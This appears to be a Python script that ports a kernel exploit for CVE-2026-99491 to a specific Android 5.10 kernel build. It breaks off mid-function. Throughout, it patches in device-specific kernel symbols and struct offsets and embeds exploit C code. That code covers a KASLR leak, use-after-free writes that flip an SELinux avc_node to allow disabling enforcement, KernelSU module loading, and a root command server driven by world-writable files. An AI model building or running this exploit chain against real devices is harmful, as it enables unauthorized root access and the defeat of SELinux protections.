#!/usr/bin/env python3
"""Create the garnet-diting 5.10.246 source set from the pristine 5.15 reference.

Reads ../upstream/CVE-2026-99491 (never modified) and writes patched copies to
tool/src.  Every substitution is asserted so a changed upstream file fails
loudly instead of producing a silently wrong binary.
"""
import os
import shutil
import sys

HERE = os.path.dirname(os.path.abspath(__file__))
REF = os.path.normpath(os.path.join(HERE, "..", "upstream", "CVE-2026-99491"))
DST = os.path.join(HERE, "src")

FILES = [
    ("src/exp.c", "exp.c"),
    ("src/poc.c", "poc.c"),
    ("src/ksu_boot.c", "ksu_boot.c"),
    ("src/ksu_boot.h", "ksu_boot.h"),
    ("src/ko_patch.c", "ko_patch.c"),
    ("scripts/leak/leakgen.c", "leakgen.c"),
]

REPL = [
    # --- kernel symbols (garnet vmlinux .symtab) ---
    ("#define SYM_UHID_WORKER     0xffffffc009762578ULL /* add_worker.cfi_jt */",
     "#define SYM_UHID_WORKER     0xffffffc00983eaf8ULL /* add_worker.cfi_jt */"),
    ("#define SYM_EVDEV_EVENTS    0xffffffc008f25450ULL /* evdev_events */",
     "#define SYM_EVDEV_EVENTS    0xffffffc008f69b2cULL /* evdev_events */"),
    ("#define SYM_EVDEV_EVENTS_JT 0xffffffc009737228ULL /* evdev_events.cfi_jt */",
     "#define SYM_EVDEV_EVENTS_JT 0xffffffc009816178ULL /* evdev_events.cfi_jt */"),
    ("#define SYM_SELINUX_BLOB_SIZES 0xffffffc00a152cc8ULL /* selinux_blob_sizes */",
     "#define SYM_SELINUX_BLOB_SIZES 0xffffffc00a2fac40ULL /* selinux_blob_sizes */"),
    ("#define SYM_SELINUX_STATE   0xffffffc00ad99cf0ULL /* enforcing@0, checkreqprot@1,\n                                                   * initialized@2, policycap@3 */",
     "#define SYM_SELINUX_STATE   0xffffffc00aa53b90ULL /* enforcing@0, checkreqprot@1,\n                                                   * initialized@2, policycap@3 */"),
    # --- input_dev tail (garnet 5.10.246: h_list 0x5c0, num/max/vals 0x5e0/0x5e4/0x5e8) ---
    ("#define DEV_H_LIST       1488", "#define DEV_H_LIST       1472"),
    ("#define DEV_NUM_VALS     1520", "#define DEV_NUM_VALS     1504"),
    ("#define DEV_MAX_VALS     1524", "#define DEV_MAX_VALS     1508"),
    ("#define DEV_VALS         1528", "#define DEV_VALS         1512"),
    # --- cred trace selectors (garnet) ---
    (" *    (bytes_req 0xb0, prepare_creds call-site low21 0x18a128) and the",
     " *    (bytes_req 0xa8, prepare_creds call-site low21 0x18585c) and the"),
    (" * Offsets are for the 5.15.178 device build (vmlinux .symtab +",
     " * Offsets are for the garnet 5.10.246 device build (vmlinux .symtab +"),
    ("#define CRED_REQ 0xb0ULL        /* sizeof(struct cred) */",
     "#define CRED_REQ 0xa8ULL        /* sizeof(struct cred) */"),
    ("#define CRED_SITE_LOW21 0x18a128UL /* prepare_creds -> cred_jar alloc */",
     "#define CRED_SITE_LOW21 0x18585cUL /* prepare_creds -> cred_jar alloc */"),
    ("#define BLOB_SITE_LOW21 0xa4af8UL  /* lsm_cred_alloc -> kzalloc(blob) */",
     "#define BLOB_SITE_LOW21 0xbc868UL  /* security_prepare_creds -> __kmalloc(blob) */"),
    # --- AVC node allocation site (garnet) ---
    ("#define AVC_SITE_LOW21 0xaca00UL", "#define AVC_SITE_LOW21 0xc44e0UL"),
]

ROOTSERVER_CODE = r'''
/* --- garnet/diting temp-root command server ------------------------- */
#include <stdarg.h>
#include <sys/prctl.h>
#include <sys/syscall.h>

#ifndef SYS_capget
#define SYS_capget 90
#endif
#ifndef SYS_capset
#define SYS_capset 91
#endif

#define RS_CMD    "/data/local/tmp/cve99491.cmd"
#define RS_OUT    "/data/local/tmp/cve99491.cmd.out"
#define RS_STATUS "/data/local/tmp/cve99491.cmd.status"
#define RS_LOG    "/data/local/tmp/cve99491.srv.log"

/* Legacy in-process root command server: kept in source, disabled for now. */
#define DITING_ENABLE_ROOT_SERVER 0

/* Diagnostics survive the parent's proof-file cleanup. */
static int rs_log_fd = -1;

static void rs_log(const char *fmt, ...) {
    char b[256];
    va_list ap;
    int n;

    if (rs_log_fd < 0)
        return;
    va_start(ap, fmt);
    n = vsnprintf(b, sizeof(b), fmt, ap);
    va_end(ap);
    if (n > 0) {
        size_t len = (size_t)n;

        if (len >= sizeof(b))
            len = sizeof(b) - 1;
        (void)!write(rs_log_fd, b, len);
    }
}

/* run.sh pre-creates the command/proof files world-writable.  Opening an
 * existing file does not need directory write, which this process lacks
 * (fsuid/fsgid 0 fall into the "other" class of a 0771 directory).  Keep the
 * O_CREAT fallback for the standalone `exp rootserver` test.  O_NOFOLLOW
 * rejects a symlink planted in the shared /data/local/tmp directory. */
static int rs_open_write(const char *path) {
    int f = open(path, O_WRONLY | O_TRUNC | O_NOFOLLOW | O_CLOEXEC);
    struct stat st;

    if (f < 0 && errno != ELOOP)
        f = open(path, O_CREAT | O_WRONLY | O_TRUNC | O_NOFOLLOW | O_CLOEXEC,
                 0666);
    if (f < 0)
        return f;
    if (fstat(f, &st) != 0 || !S_ISREG(st.st_mode)) {
        close(f);
        return -1;
    }
    (void)fchmod(f, 0666);
    return f;
}

static void rs_clear_cmd(int fd) {
    if (fd >= 0 && ftruncate(fd, 0) == 0)
        return;
    {
        int f = open(RS_CMD, O_WRONLY | O_TRUNC | O_NOFOLLOW | O_CLOEXEC);

        if (f >= 0)
            close(f);
    }
}

/* capget/capset ABI (Linux _LINUX_CAPABILITY_VERSION_3). */
struct rs_cap_hdr {
    uint32_t version;
    int pid;
};

struct rs_cap_data {
    uint32_t effective;
    uint32_t permitted;
    uint32_t inheritable;
};

/* The kernel patches this process's cred to CapEff=CapPrm=
 * 0x0005000e0005000e with CapBnd=0xe.  No exec happens between that patch
 * and the server, so the server keeps the full effective set.  Exec'd
 * commands are limited by the bounding set, so move the bounding-set DAC
 * caps into inheritable and raise them as ambient: ambient survives exec of
 * an unprivileged file.  capset() allows inheritable to grow from the
 * permitted set (no CAP_SETPCAP needed here); ambient raise then only needs
 * permitted + inheritable.  Report exactly what the kernel accepted. */
static void rs_caps_init(void) {
    struct rs_cap_hdr h;
    struct rs_cap_data d[2];
    unsigned long long eff, prm, inh, bnd = 0, amb = 0;
    int err = 0;

    memset(d, 0, sizeof(d));
    h.version = 0x20080522u;    /* _LINUX_CAPABILITY_VERSION_3 */
    h.pid = 0;
    if (syscall(SYS_capget, &h, d) != 0) {
        printf("CAPS_PREP capget errno=%d\n", errno);
        rs_log("caps capget errno=%d\n", errno);
        return;
    }
    eff = ((unsigned long long)d[1].effective << 32) | d[0].effective;
    prm = ((unsigned long long)d[1].permitted << 32) | d[0].permitted;
    inh = ((unsigned long long)d[1].inheritable << 32) | d[0].inheritable;
    {
        int sf = open("/proc/self/status", O_RDONLY);

        if (sf >= 0) {
            char sb[4096];
            int sl = (int)read(sf, sb, sizeof(sb) - 1);

            close(sf);
            if (sl > 0) {
                char *p;

                sb[sl] = 0;
                p = strstr(sb, "CapBnd:");
                if (p)
                    bnd = strtoull(p + 7, NULL, 16);
            }
        }
    }
    inh |= prm & bnd;
    d[0].effective = (uint32_t)eff;
    d[1].effective = (uint32_t)(eff >> 32);
    d[0].permitted = (uint32_t)prm;
    d[1].permitted = (uint32_t)(prm >> 32);
    d[0].inheritable = (uint32_t)inh;
    d[1].inheritable = (uint32_t)(inh >> 32);
    if (syscall(SYS_capset, &h, d) != 0)
        err = errno;
    for (int c = 0; c < 64; c++) {
        if (!((bnd >> c) & 1) || !((prm >> c) & 1))
            continue;
        if (prctl(PR_CAP_AMBIENT, PR_CAP_AMBIENT_RAISE, c, 0, 0) != 0)
            err = errno;
        else
            amb |= 1ULL << c;
    }
    printf("CAPS_PREP eff=%#llx prm=%#llx inh=%#llx bnd=%#llx amb=%#llx "
           "errno=%d\n", eff, prm, inh, bnd, amb, err);
    rs_log("caps eff=%#llx prm=%#llx inh=%#llx bnd=%#llx amb=%#llx "
           "errno=%d\n", eff, prm, inh, bnd, amb, err);
    fflush(stdout);
}

static void rs_proof(const char *tag) {
    char ctx[128] = "?";
    char caps[512] = "";
    int enf = -1;
    int cf = open("/proc/self/attr/current", O_RDONLY);

    if (cf >= 0) {
        int n = (int)read(cf, ctx, sizeof(ctx) - 1);

        close(cf);
        if (n > 0) {
            while (n > 0 && (ctx[n - 1] == '\n' || ctx[n - 1] == 0))
                n--;
            ctx[n] = 0;
        }
    }
    {
        int sf = open("/proc/self/status", O_RDONLY);

        if (sf >= 0) {
            char sb[4096];
            int sl = (int)read(sf, sb, sizeof(sb) - 1);

            close(sf);
            if (sl > 0) {
                static const char *keys[] = {
                    "Uid:", "Gid:", "CapInh:", "CapPrm:", "CapEff:",
                    "CapBnd:", "CapAmb:"
                };
                size_t cl = 0;

                sb[sl] = 0;
                for (size_t k = 0; k < sizeof(keys) / sizeof(keys[0]); k++) {
                    char *p = strstr(sb, keys[k]);
                    if (!p)
                        continue;
                    char *e = strchr(p, '\n');
                    int len = e ? (int)(e - p) : (int)strlen(p);

                    if (cl + (size_t)len + 2 < sizeof(caps)) {
                        memcpy(caps + cl, p, (size_t)len);
                        cl += (size_t)len;
                        caps[cl++] = '\n';
                        caps[cl] = 0;
                    }
                }
            }
        }
    }
    {
        int ef = open("/sys/fs/selinux/enforce", O_RDONLY);

        if (ef >= 0) {
            char b[8] = "";
            int n = (int)read(ef, b, sizeof(b) - 1);

            close(ef);
            if (n > 0)
                enf = atoi(b);
        }
    }
    printf("%s uid=%u euid=%u gid=%u pid=%d enforce=%d\nctx=%s\n%s",
           tag, (unsigned)getuid(), (unsigned)geteuid(), (unsigned)getgid(),
           (int)getpid(), enf, ctx, caps);
    fflush(stdout);
}

static void rs_exec(char *line) {
    char *argv[32];
    int ac = 0;
    char *p = line;

    /* Split in place, honouring single/double quotes so callers can send
     * e.g. grep -E "Cap(Inh|Prm|Eff|Bnd)" /proc/self/status.  No escape
     * processing; a quote only groups (and is removed). */
    while (*p && ac < 31) {
        char *w, *r;
        int q = 0;

        while (*p == ' ' || *p == '\t')
            p++;
        if (!*p)
            break;
        argv[ac++] = p;
        w = p;
        r = p;
        while (*r) {
            if (q) {
                if (*r == q)
                    q = 0;
                else
                    *w++ = *r;
                r++;
            } else if (*r == '\'' || *r == '"') {
                q = (unsigned char)*r++;
            } else if (*r == ' ' || *r == '\t') {
                break;
            } else {
                *w++ = *r++;
            }
        }
        if (*r)
            r++;
        *w = 0;
        p = r;
    }
    argv[ac] = NULL;
    if (!ac)
        return;
    rs_log("exec ac=%d argv0=%s\n", ac, argv[0]);
    printf("SRV exec %s\n", argv[0]);
    {
        /* Clear the previous status in place so the client's wait cannot
         * see a stale rc. */
        int sf0 = rs_open_write(RS_STATUS);

        if (sf0 >= 0)
            close(sf0);
    }
    {
        pid_t pid = fork();

        if (pid == 0) {
            int of = rs_open_write(RS_OUT);
            int oe = errno;

            rs_log("exec child open out rc=%d errno=%d\n", of, oe);
            if (of >= 0) {
                dup2(of, 1);
                dup2(of, 2);
                if (of > 2)
                    close(of);
            }
            {
                int nf = open("/dev/null", O_RDONLY);

                if (nf >= 0) {
                    dup2(nf, 0);
                    if (nf > 2)
                        close(nf);
                }
            }
            for (int i = 3; i < 64; i++)
                close(i);
            execv(argv[0], argv);
            if (errno == ENOENT && !strchr(argv[0], '/')) {
                char pb[256];

                snprintf(pb, sizeof(pb), "/system/bin/%s", argv[0]);
                execv(pb, argv);
            }
            execvp(argv[0], argv);
            rs_log("exec child execv failed argv0=%s errno=%d\n",
                   argv[0], errno);
            _exit(127);
        }
        if (pid > 0) {
            int st = 0;

            waitpid(pid, &st, 0);
            rs_log("exec child pid=%d rc=%#x\n", (int)pid, st);
            printf("SRV exec rc=%#x\n", st);
            {
                int sf = rs_open_write(RS_STATUS);
                int se = errno;

                rs_log("exec open status rc=%d errno=%d\n", sf, se);
                if (sf >= 0) {
                    char b[64];
                    int n = snprintf(b, sizeof b, "rc=%d\n", st);

                    (void)!write(sf, b, (size_t)n);
                    close(sf);
                }
            }
        } else {
            int ef = errno;
            int sf;

            rs_log("exec fork failed errno=%d\n", ef);
            sf = rs_open_write(RS_STATUS);
            if (sf >= 0) {
                char b[64];
                int n = snprintf(b, sizeof b, "rc=%d errno=%d\n", -1, ef);

                (void)!write(sf, b, (size_t)n);
                close(sf);
            }
        }
    }
}

static int rootserver_main(void) {
    time_t end;
    int it = 0;
    int last_err = 0;
    int shown_err = 0;

    setvbuf(stdout, NULL, _IONBF, 0);
    /* run.sh pre-creates this 0666; the O_CREAT fallback is only for the
     * standalone `exp rootserver` test. */
    rs_log_fd = open(RS_LOG, O_WRONLY | O_APPEND | O_NOFOLLOW | O_CLOEXEC);
    if (rs_log_fd < 0 && errno != ELOOP)
        rs_log_fd = open(RS_LOG, O_CREAT | O_WRONLY | O_APPEND | O_NOFOLLOW |
                         O_CLOEXEC, 0666);
    if (rs_log_fd >= 0)
        (void)fchmod(rs_log_fd, 0666);
    rs_log("server start pid=%d uid=%u euid=%u logfd=%d errno=%d\n",
           (int)getpid(), (unsigned)getuid(), (unsigned)geteuid(),
           rs_log_fd, errno);
    printf("SRV start pid=%d uid=%u euid=%u logfd=%d\n", (int)getpid(),
           (unsigned)getuid(), (unsigned)geteuid(), rs_log_fd);
    {
        int df = open("/data/local/tmp", O_RDONLY | O_DIRECTORY);
        int de = errno;

        rs_log("server opendir tmp rc=%d errno=%d\n", df, de);
        if (df >= 0)
            close(df);
    }
    /* Do not unlink: this process has fsuid/fsgid 0, so it falls into the
     * "other" class of the 0771 /data/local/tmp and unlink() needs a
     * directory write (plus a DAC_OVERRIDE capability the shell domain does
     * not grant).  Unlink would also race a command pushed early.  Clear
     * the pre-created files in place instead. */
    {
        int f = rs_open_write(RS_OUT);

        rs_log("server truncate out rc=%d errno=%d\n", f, errno);
        if (f >= 0)
            close(f);
        f = rs_open_write(RS_STATUS);
        rs_log("server truncate status rc=%d errno=%d\n", f, errno);
        if (f >= 0)
            close(f);
        f = rs_open_write(RS_CMD);
        rs_log("server truncate cmd rc=%d errno=%d\n", f, errno);
        if (f >= 0)
            close(f);
    }
    rs_caps_init();
    rs_proof("ROOTSERVER");
    end = time(NULL) + 300;
    while (time(NULL) < end) {
        int cf = open(RS_CMD, O_RDWR | O_NOFOLLOW | O_CLOEXEC);

        if (cf < 0 && errno == EACCES)
            cf = open(RS_CMD, O_RDONLY | O_NOFOLLOW | O_CLOEXEC);
        if (cf >= 0) {
            char line[512];
            ssize_t n = read(cf, line, sizeof(line) - 1);
            int re = errno;

            /* The client truncates and writes in place.  Only act on a
             * complete line so a poll that catches a partial write is
             * retried instead of executing a truncated command. */
            if (n > 0 &&
                (line[n - 1] == '\n' || line[n - 1] == '\r')) {
                line[n] = 0;
                while (n > 0 &&
                       (line[n - 1] == '\n' || line[n - 1] == '\r'))
                    line[--n] = 0;
                rs_log("poll cmd n=%d line=%s\n", (int)n, line);
                printf("SRV cmd %s\n", line);
                rs_clear_cmd(cf);
                close(cf);
                cf = -1;
                if (!strcmp(line, "quit")) {
                    rs_log("server quit\n");
                    break;
                }
                rs_exec(line);
            } else {
                if (n > 0)
                    rs_log("poll partial n=%d\n", (int)n);
                close(cf);
                cf = -1;
            }
            if (cf < 0)
                last_err = 0;
            (void)re;
        } else if (errno != last_err) {
            rs_log("poll open errno=%d it=%d\n", errno, it);
            if (shown_err < 5) {
                printf("SRV poll open errno=%d it=%d\n", errno, it);
                shown_err++;
            }
            last_err = errno;
        }
        if ((++it % 50) == 0)
            rs_log("poll alive it=%d\n", it);
        usleep(100000);
    }
    rs_log("server exit it=%d\n", it);
    printf("SRV exit it=%d\n", it);
    rs_proof("ROOTSERVER_EXIT");
    return 0;
}

'''

LEAK_CMD = r'''
    /* garnet/diting: leak-only stage (validates the ToolSerial OOB + evdev read
     * before any kernel write). */
    if (argc > 1 && !strcmp(argv[1], "rootserver")) {
#if DITING_ENABLE_ROOT_SERVER
        return rootserver_main();
#else
        (void)&rootserver_main;
        fprintf(stderr, "[-] rootserver is disabled in this build\n");
        return 1;
#endif
    }
    if (argc > 1 && !strcmp(argv[1], "leak")) {
        int lcpu = 0;
        unsigned llo = 0, lhi = 0;
        int lok = 0;

        for (int i = 2; i < argc; i++) {
            if (!strcmp(argv[i], "--cpu")) {
                long lv;

                if (i + 1 >= argc ||
                    parse_long_range(argv[++i], 0, CPU_SETSIZE - 1,
                                     &lv) != 0) {
                    fprintf(stderr, "[-] invalid --cpu value\n");
                    return 2;
                }
                lcpu = (int)lv;
            } else {
                fprintf(stderr, "[-] unknown leak option: %s\n", argv[i]);
                return 2;
            }
        }
        {
            cpu_set_t set;

            CPU_ZERO(&set);
            CPU_SET(lcpu, &set);
            if (sched_setaffinity(0, sizeof(set), &set) != 0) {
                perror("sched_setaffinity");
                return 1;
            }
        }
        for (int a = 0; a < 4 && !lok; a++) {
            if (a)
                usleep(200000);
            if (leak_word(2288, &llo) == 0 && leak_word(2289, &lhi) == 0)
                lok = 1;
        }
        if (!lok) {
            fprintf(stderr, "[-] KASLR leak failed\n");
            return 1;
        }
        {
            unsigned long long worker = ((unsigned long long)lhi << 32) | llo;
            unsigned long long slide = worker - SYM_UHID_WORKER;

            printf("[+] worker.func = %#llx  slide = %#llx\n", worker, slide);
            /* KASLR slide is 2 MiB aligned, so the low 12 bits of the
             * leaked cfi_jt must still match the link-time address. */
            return ((worker >> 48) == 0xffff &&
                    (worker & 0xfff) == (SYM_UHID_WORKER & 0xfff)) ? 0 : 1;
        }
    }
    /* garnet/diting: tracefs trigger smoke test. */
    if (argc > 1 && !strcmp(argv[1], "trace")) {
        int rc = trace_prepare();

        printf("trace_prepare=%d\n", rc);
        return rc ? 1 : 0;
    }
'''

# Collect every unique avc_node allocated in the window, in order.
AVC_FN = r'''#define AVC_MAX_CAND 8

static int trace_avc_ptrs(const unsigned char *b, size_t n, int pid,
                          unsigned long long *out, int max) {
    int nseen = 0;

    if (max <= 0)
        return 0;
    for (size_t base = 0; base + TR_PAGE <= n; base += TR_PAGE) {
        unsigned long long commit = trace_u64(b, base + 8);
        size_t o = base + 16, end = base + 16 + commit;
        if (end > base + TR_PAGE)
            end = base + TR_PAGE;
        while (o + 4 <= end) {
            unsigned hdr = trace_u32(b, o), tl = hdr & 31, td = hdr >> 5;
            size_t total;
            int data = 0;
            if (tl == 29) {
                if (!td || o + 8 > end)
                    break;
                total = 4 + (size_t)trace_u32(b, o + 4);
            } else if (tl == 30 || tl == 31) {
                total = 8;
            } else if (tl == 0) {
                if (o + 8 > end)
                    break;
                total = 4 + (size_t)trace_u32(b, o + 4);
                data = 1;
            } else {
                total = 4 + (size_t)tl * 4;
                data = 1;
            }
            if (total < 4 || total > end - o)
                break;
            size_t p = o + (tl == 0 ? 8 : 4);
            if (data && total >= 28 && p + 41 <= end) {
                if ((int)trace_u32(b, p + 4) == pid) {
                    unsigned long long site = trace_u64(b, p + 8);
                    unsigned long long ptr = trace_u64(b, p + 16);

                    if ((site & 0x1fffff) == AVC_SITE_LOW21 && ptr) {
                        int dup = 0;

                        for (int k = 0; k < nseen; k++)
                            if (out[k] == ptr) {
                                dup = 1;
                                break;
                            }
                        if (!dup) {
                            if (nseen == max) {
                                memmove(out, out + 1,
                                        (size_t)(max - 1) * sizeof(out[0]));
                                nseen--;
                            }
                            out[nseen++] = ptr;
                        }
                    }
                }
            }
            if (total < 4)
                break;
            o += total;
        }
    }
    return nseen;
}
'''

B_BLOCK = r'''        } else if (c == 'B') {
            /* Trigger the setenforce AVC check under the kmem trace and
             * report the avc_node candidates.  The enforce file is opened
             * through its owner DAC bits (fsuid 0); the write is denied
             * until the parent patches the node's flags.
             *
             * A trace window can contain more than the setenforce node:
             * the enforce chr_file open check and the tracefs writes also
             * allocate avc_nodes.  Those are prewarmed outside the window
             * (below), and every remaining candidate is reported with its
             * allocation order.  A node is reported only when the run
             * starts at enforcing=1 and the 0-write was really denied. */
            unsigned long long cand[AVC_MAX_CAND];
            int ncand = 0;
            unsigned char *tb = NULL;
            int cpu = sched_getcpu();
            int open_ok = 0, oerr = 0;
            int efd = -1;
            unsigned fsu = child_fsuid();
            int pre_enf = selinux_enforce_now();
            int post_enf = -1;

            memset(cand, 0, sizeof(cand));
            if (cpu < 0)
                cpu = 0;
            /* Pin this child to the CPU it is running on for the whole
             * AVC window, so the write(efd) allocation and the trace
             * read happen on the same per-CPU ring buffer regardless
             * of the --cpu mask passed by the parent. */
            {
                cpu_set_t one;

                CPU_ZERO(&one);
                CPU_SET(cpu, &one);
                (void)sched_setaffinity(0, sizeof(one), &one);
            }
            if (pre_enf == 0) {
                int rf = open("/sys/fs/selinux/enforce", O_WRONLY);

                if (rf >= 0) {
                    (void)!write(rf, "1", 1);
                    close(rf);
                }
                pre_enf = selinux_enforce_now();
            }
            if (pre_enf != 1)
                goto b_report;
            /* Outside the trace window: warm the tracefs write decision and
             * the enforce chr_file open decision, so the window contains
             * only the security:setenforce allocation. */
            trace_wr(TR_PATH "/tracing_on", "0");
            efd = open("/sys/fs/selinux/enforce", O_WRONLY);
            if (efd < 0) {
                oerr = errno;
                post_enf = selinux_enforce_now();
                goto b_report;
            }
            open_ok = 1;
            trace_reset();
            trace_wr(TR_PATH "/tracing_on", "1");
            (void)!write(efd, "0", 1);
            close(efd);
            efd = -1;
            trace_wr(TR_PATH "/tracing_on", "0");
            post_enf = selinux_enforce_now();
            tb = malloc(TRACE_BUF_BYTES);
            if (tb) {
                long tn = trace_read_cpu(cpu, tb, TRACE_BUF_BYTES);

                if (tn > 0 && post_enf == 1)
                    ncand = trace_avc_ptrs(tb, (size_t)tn, (int)getpid(),
                                           cand, AVC_MAX_CAND);
                free(tb);
            }
b_report:
            printf("[child] avc trigger pre=%d open=%d errno=%d fsuid=%u "
                   "post=%d candidates=%d", pre_enf, open_ok, oerr, fsu,
                   post_enf, ncand);
            for (int k = 0; k < ncand; k++)
                printf(" %#llx", cand[k]);
            printf("\n");
            {
                struct {
                    uint64_t cand[8];
                    uint32_t ncand;
                    uint32_t open_ok;
                    uint32_t oerr;
                    uint32_t fsuid;
                    uint32_t pre_enf;
                    uint32_t post_enf;
                } rb;
                int rep_n = ncand > 8 ? 8 : ncand;

                memset(&rb, 0, sizeof(rb));
                for (int k = 0; k < rep_n; k++)
                    rb.cand[k] = cand[ncand - rep_n + k];
                rb.ncand = (uint32_t)rep_n;
                rb.open_ok = (uint32_t)open_ok;
                rb.oerr = (uint32_t)oerr;
                rb.fsuid = fsu;
                rb.pre_enf = (uint32_t)pre_enf;
                rb.post_enf = (uint32_t)post_enf;
                (void)!write(4, &rb, sizeof(rb));
            }
'''

AVC_PARENT = r'''    int avc_ok = 0;
    long avc_t0_ms = now_ms();
    int avc_rounds_done = 0;
    uint64_t avc_used[128];
    int avc_used_n = 0;
    uint64_t avc_pending[8];
    int avc_pending_n = 0;

#ifndef NO_KSU
    setenv("KSUD_MODE", ksud_mode ? "late-load" : "finit_module", 1);
    if (ksu_preprepare_module(slide, syms) != 0)
        printf("[-] module pre-patch failed\n");
#endif
    (void)direct_uaf_write_syn(R + 0x1c, spray_n, spread_ms);
    spray_drain();
    int avc_max_rounds = (int)attempts;
    if (avc_max_rounds < 1) avc_max_rounds = 4;
    else if (avc_max_rounds > 16) avc_max_rounds = 16;
    printf("[*] avc: max_rounds=%d (--attempts=%ld)\n", avc_max_rounds, attempts);
    for (int round = 0; round < avc_max_rounds && !avc_ok; round++) {
        struct {
            uint64_t cand[8];
            uint32_t ncand;
            uint32_t open_ok;
            uint32_t oerr;
            uint32_t fsuid;
            uint32_t pre_enf;
            uint32_t post_enf;
        } rb;
        uint32_t enf = 0xffffffffu;
        int trig_try;
        int b_done = 0;
        int b_rc = 0;   /* 0=have candidates, 1=skip round, 2=stop */

        avc_rounds_done++;
        for (trig_try = 0; trig_try < 5; trig_try++) {
            memset(&rb, 0, sizeof(rb));
            if (write(go, "B", 1) != 1) {
                b_rc = 2;
                break;
            }
            if (read_full(st, &rb, sizeof(rb)) != 0) {
                b_rc = 2;
                break;
            }
            printf("[*] avc: round %d pre=%u open=%u errno=%u fsuid=%u "
                   "post=%d candidates=%u", round + 1, rb.pre_enf, rb.open_ok,
                   rb.oerr, rb.fsuid, (int)rb.post_enf, rb.ncand);
            for (unsigned k = 0; k < rb.ncand && k < 8; k++)
                printf(" %#llx", (unsigned long long)rb.cand[k]);
            printf("\n");
            if (!rb.open_ok) {
                (void)direct_uaf_write_syn(R + 0x1c, spray_n, spread_ms);
                spray_drain();
                b_rc = 1;
                break;
            }
            if (rb.post_enf != 1) {
                printf("[-] avc: setenforce write was not denied "
                       "(pre=%u post=%u); refusing to patch\n",
                       rb.pre_enf, rb.post_enf);
                b_rc = 2;
                break;
            }
            if (rb.ncand && rb.cand[0]) {
                b_done = 1;
                break;
            }
            if (avc_sched_n > 0 && avc_pending_n > 0 && trig_try < 4) {
                int inv_ok = 0;

                printf("[*] avc: no fresh candidate; re-invalidating "
                       "previous key(s) (%d/5)\n", trig_try + 1);
                for (int k = 0; k < avc_pending_n; k++) {
                    if (direct_uaf_write_syn(avc_pending[k], spray_n,
                                             spread_ms) < 0)
                        break;
                    spray_drain();
                    inv_ok++;
                }
                if (inv_ok != avc_pending_n) {
                    fprintf(stderr, "[-] avc: key invalidate failed\n");
                    b_rc = 2;
                    break;
                }
                continue;
            }
            printf("[-] avc: no candidate node\n");
            b_rc = 2;
            break;
        }
        if (b_rc == 1)
            continue;
        if (b_rc == 2 || !b_done)
            break;
        if (!rb.ncand || !rb.cand[0]) {
            printf("[-] avc: no candidate node\n");
            break;
        }
        /* Pick the newest candidate (last allocated): security:setenforce
         * is checked after file:write, so the newest avc_node is the one
         * we need.  Patch only it to avoid touching a file:write node
         * that may carry extended permissions (xp_node).  Retry up to 4
         * rounds (fresh B trigger) if the newest is not setenforce. */
        {
            int rep_n = (int)(rb.ncand > 8 ? 8 : rb.ncand);
            int ci = rep_n - 1;

            (void)direct_uaf_write(rb.cand[ci] + 28, spray_n, spread_ms);
            spray_drain();
            usleep(patch_delay_ms * 1000);
            if (write(go, "R", 1) != 1)
                break;
            if (read_full(st, &enf, sizeof(enf)) != 0)
                break;
            printf("[*] avc: newest-cand[%d] enforce=%u\n", ci, enf);
            if (enf == 0)
                avc_ok = 1;
        }
        if (!avc_ok)
            continue;
        break;
    }
    printf("[timing] avc total=%ldms rounds=%d result=%s\n",
           now_ms() - avc_t0_ms, avc_rounds_done,
           avc_ok ? "ok" : "fail");
    if (!avc_ok) {
        fprintf(stderr, "[-] avc: setenforce grant failed\n");
        /* Do not tear down devices or spray on the failure path: another
         * trigger can turn a bad node into a panic.  Stop the oracle
         * child and leave immediately. */
        if (go >= 0) {
            char q = 'Q';

            (void)!write(go, &q, 1);
        }
        _exit(1);
    }
'''

STEP6_OLD = r'''    /* 6. Hand the KSU stage its slide and symbol path; the command pipe
     *    is dead after the domain move, so it is a file. */
    {
        int kf = open("/data/local/tmp/ksu.cfg",
                      O_CREAT | O_WRONLY | O_TRUNC, 0644);

        if (kf >= 0) {
            char kb[320];
            int kn = snprintf(kb, sizeof kb, "inline %#llx %s\n", slide,
                              syms);

            (void)!write(kf, kb, (size_t)kn);
            close(kf);
        }
    }
'''

STEP6_NEW = r'''#ifndef NO_KSU
    /* 6. Hand the KSU stage its slide and symbol path; the command pipe
     *    is dead after the domain move, so it is a file. */
    {
        int kf = open("/data/local/tmp/ksu.cfg",
                      O_CREAT | O_WRONLY | O_TRUNC | O_NOFOLLOW | O_CLOEXEC,
                      0644);
        int cfg_bad = 0;

        if (kf < 0) {
            fprintf(stderr, "[-] ksu.cfg open failed errno=%d\n", errno);
            cfg_bad = 1;
        } else {
            char kb[512];
            int kn = snprintf(kb, sizeof kb, "inline %#llx %s %s\n", slide,
                              syms, ksud_mode ? "late-load" : "finit_module");

            if (kn < 0 || (size_t)kn >= sizeof kb) {
                fprintf(stderr, "[-] ksu.cfg entry too long (syms=%s)\n",
                        syms);
                cfg_bad = 1;
            } else if (write(kf, kb, (size_t)kn) != kn) {
                fprintf(stderr, "[-] ksu.cfg write failed errno=%d\n",
                        errno);
                cfg_bad = 1;
            }
            if (close(kf) != 0) {
                fprintf(stderr, "[-] ksu.cfg close failed errno=%d\n",
                        errno);
                cfg_bad = 1;
            }
        }
        if (cfg_bad) {
            if (go >= 0) {
                char q = 'Q';

                (void)!write(go, &q, 1);
            }
            _exit(1);
        }
    }
#else
    (void)syms;
#endif
'''

STEP9_OLD = r'''    /* 9. The child loads the pre-patched module inside the permissive
     *    window, restores Enforcing, installs ksud and grants root. */
    {
        long dl = now_ms() + 180000;

        while (now_ms() < dl) {
            int kf = open("/data/local/tmp/cve99491.ksu.out", O_RDONLY);

            if (kf >= 0) {
                char kb[4096];
                ssize_t kn = read(kf, kb, sizeof(kb) - 1);

                close(kf);
                if (kn > 0) {
                    kb[kn] = 0;
                    if (strstr(kb, "KSU_DONE"))
                        break;
                }
            }
            usleep(200000);
        }
        printf("[*] ksu stage finished\n");
    }
'''

STEP9_NEW = r'''    /* 9. Wait (bounded) for the child's final shell proof to land.  The KSU
     *    build runs finit_module + ksud install inside the child before it
     *    opens cve99491.sh.out, so give it a larger window. */
    {
        int saw_final = 0;
#ifdef NO_KSU
        long dl = now_ms() + 30000;
#else
        long dl = now_ms() + 180000;
#endif

        while (now_ms() < dl) {
            int sf = open("/data/local/tmp/cve99491.sh.out",
                          O_RDONLY | O_NOFOLLOW | O_CLOEXEC);

            if (sf >= 0) {
                char sb[64];
                ssize_t sn = read(sf, sb, sizeof(sb));

                close(sf);
                if (sn > 0) {
                    saw_final = 1;
                    break;
                }
            }
            usleep(100000);
        }
        if (saw_final) {
#ifdef NO_KSU
            printf("[*] child final stage finished (ksu disabled)\n");
#else
